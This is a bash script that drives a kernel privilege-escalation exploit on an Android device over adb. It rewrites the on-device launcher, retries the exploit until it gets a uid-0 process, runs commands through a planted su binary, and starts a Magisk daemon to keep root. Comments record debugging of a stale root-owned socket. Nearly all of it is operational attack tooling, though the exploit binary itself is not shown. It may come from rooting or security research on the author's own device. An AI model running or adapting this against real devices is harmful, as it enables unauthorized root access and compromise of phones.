#!/usr/bin/env bash
# afu-magisk-combo2.sh [N] -- exploit -> doors open -> drive the Magisk bring-up over the root channel,
# with an ISOLATED, FRESH channel home so a stale root-owned /data/local/tmp/glroot.sock cannot collide.
#
# WHY (measured 2026-10-11 17:2x): the first combo run reached DOORS-OPEN (child uid 0) but the payload's
# channel failed -- the run log shows
#     [*] runtime home=/data/local/tmp sock=/data/local/tmp/glroot.sock su=/data/local/tmp/su
#     [-] file channel: cannot open /data/local/tmp/.gl{req,out,state}: Permission denied
# and `su` was never published (`/data/local/tmp/su: inaccessible or not found`). Cause: a STALE
# root-owned `glroot.sock` (from 10-10) sits in /data/local/tmp and **shell cannot unlink it**
# (`rm: glroot.sock: Permission denied`), so the payload's bind collides. It survives reboots.
# main.c:1211-1213 derives EVERY channel path from GHOSTLOCK_HOME, so a fresh home relocates them.
#
# Combo = exploit(round141 best) + fresh-home channel + explicit Magisk drive via the root channel.
set -u
cd "$(dirname "$0")"
export MSYS_NO_PATHCONV=1
N="${1:-6}"
BIN="${BIN:-glsc}"
HOME_DIR=/data/local/tmp/glh
EK="GHOSTLOCK_HOME=$HOME_DIR;GHOSTLOCK_SYNTH_CRED=1;GHOSTLOCK_SETTLE_MINMS=3000;GHOSTLOCK_SETTLE_MAXMS=20000"
EK="$EK;GHOSTLOCK_PRESTEAL=1;GHOSTLOCK_PRESTEAL_HOLD=1;GHOSTLOCK_PRESTEAL_PAIRS=40;GHOSTLOCK_PAIRS=64"
EK="$EK;GHOSTLOCK_HANDOFF=magisk;GHOSTLOCK_MAGISK_HOME=$HOME_DIR/magisk;GHOSTLOCK_MAGISK_APPLY_POLICY=1;GHOSTLOCK_MAGISK_FROM_APP=com.topjohnwu.magisk;GHOSTLOCK_MAGISK_PROTECT_BOOT=1"
OUT="magcombo2-$(date '+%m%d_%H%M%S')"; mkdir -p "$OUT"
sh_(){ timeout 30 adb ${SERIAL:--s C101X36101815} shell "$1" 2>&1 | tr -d '\r'; }
reboot_and_wait(){ adb ${SERIAL:--s C101X36101815} reboot >/dev/null 2>&1; for i in $(seq 1 50); do sleep 6; [ "$(sh_ 'getprop sys.boot_completed')" = "1" ] && return 0; done; return 1; }
echo "BIN=$BIN N=$N HOME_DIR=$HOME_DIR OUT=$OUT" | tee "$OUT/run.txt"
# Patch the device launcher so the channel home is the FRESH dir (run.sh hard-exports
# GHOSTLOCK_HOME=/data/local/tmp, which collides with the undeletable stale root socket).
sh_ "cat > /data/local/tmp/run.sh <<'RS'
#!/system/bin/sh
cd /data/local/tmp || exit 1
export GHOSTLOCK_RECIPE=/data/local/tmp/recipe.env
export GHOSTLOCK_HOME=$HOME_DIR
echo \"=== launch \$(date) boot_id=\$(cat /proc/sys/kernel/random/boot_id) bin=\$1 ===\" >>/data/local/tmp/gl.out
exec ./\"\${1:-glsc}\" >>/data/local/tmp/gl.out 2>&1
RS
chmod 755 /data/local/tmp/run.sh; grep -n GHOSTLOCK_HOME /data/local/tmp/run.sh" | tee -a "$OUT/run.txt"
for i in $(seq 1 "$N"); do
  # fresh, shell-owned channel home + purge shell-deletable stale artifacts (never the socket)
  sh_ "rm -rf $HOME_DIR; mkdir -p $HOME_DIR; chmod 777 $HOME_DIR; rm -f /data/local/tmp/.gl_pwned /data/local/tmp/glroot.info /data/local/tmp/glroot.hook.sh /data/local/tmp/.glstage_done /data/local/tmp/.glreq 2>/dev/null; ls -la $HOME_DIR >/dev/null && echo home-ok" >/dev/null 2>&1
  echo "=== attempt $i/$N ===" | tee -a "$OUT/run.txt"
  EXTRA_KV="$EK" UNLOCK_PIN=8848 BIN="$BIN" WAIT=420 bash afu-shot-sc0.sh slot1 2>&1 | tr -d '\r' \
    | tee "$OUT/attempt-$i.log" | grep -E '^\[(verdict|keep|stray|out)\]' | tee -a "$OUT/run.txt"
  v="$(grep -m1 '\[verdict\]' "$OUT/attempt-$i.log")"
  d="$(grep -m1 '^\[out\]' "$OUT/attempt-$i.log" | awk '{print $2}')"
  case "$v" in
    *DOORS-OPEN*|*keep*|*exit\ 8*)
      echo "  *** $v  -- driving Magisk via the root channel at $HOME_DIR/su" | tee -a "$OUT/run.txt"
      sh_ "grep -aE 'file channel|runtime home|doors open|shell up' $HOME_DIR/gl.out 2>/dev/null | tail -5" | tee -a "$OUT/run.txt"
      sh_ "ls -laZ $HOME_DIR/ 2>&1" | tee -a "$OUT/run.txt"
      echo "  --- su -c id ---" | tee -a "$OUT/run.txt"
      sh_ "$HOME_DIR/su -c id 2>&1" | tee -a "$OUT/run.txt"
      echo "  --- shim --daemon ---" | tee -a "$OUT/run.txt"
      sh_ "$HOME_DIR/su -c 'GHOSTLOCK_MAGISK_FROM_APP=com.topjohnwu.magisk GHOSTLOCK_MAGISK_HOME=$HOME_DIR/magisk sh /data/local/tmp/magisk --daemon' 2>&1 | tail -25" | tee -a "$OUT/run.txt"
      sleep 10
      echo "  --- verify ---" | tee -a "$OUT/run.txt"
      sh_ 'ps -A -o PID,USER,LABEL,NAME 2>/dev/null | grep -iE "magiskd|magisk"' | tee -a "$OUT/run.txt"
      sh_ "$HOME_DIR/su -c '/debug_ramdisk/magisk -v; echo rc=\$?' 2>&1" | tee -a "$OUT/run.txt"
      sh_ "$HOME_DIR/su -c id 2>&1" | tee -a "$OUT/run.txt"
      sh_ "tail -30 $HOME_DIR/magisk-shim.log 2>&1" | tee -a "$OUT/run.txt"
      echo "=== restoring (reboot) ===" | tee -a "$OUT/run.txt"
      reboot_and_wait
      break ;;
    *) echo "  (panic/give-up; next)" | tee -a "$OUT/run.txt" ;;
  esac
done
echo "OUT=$OUT"
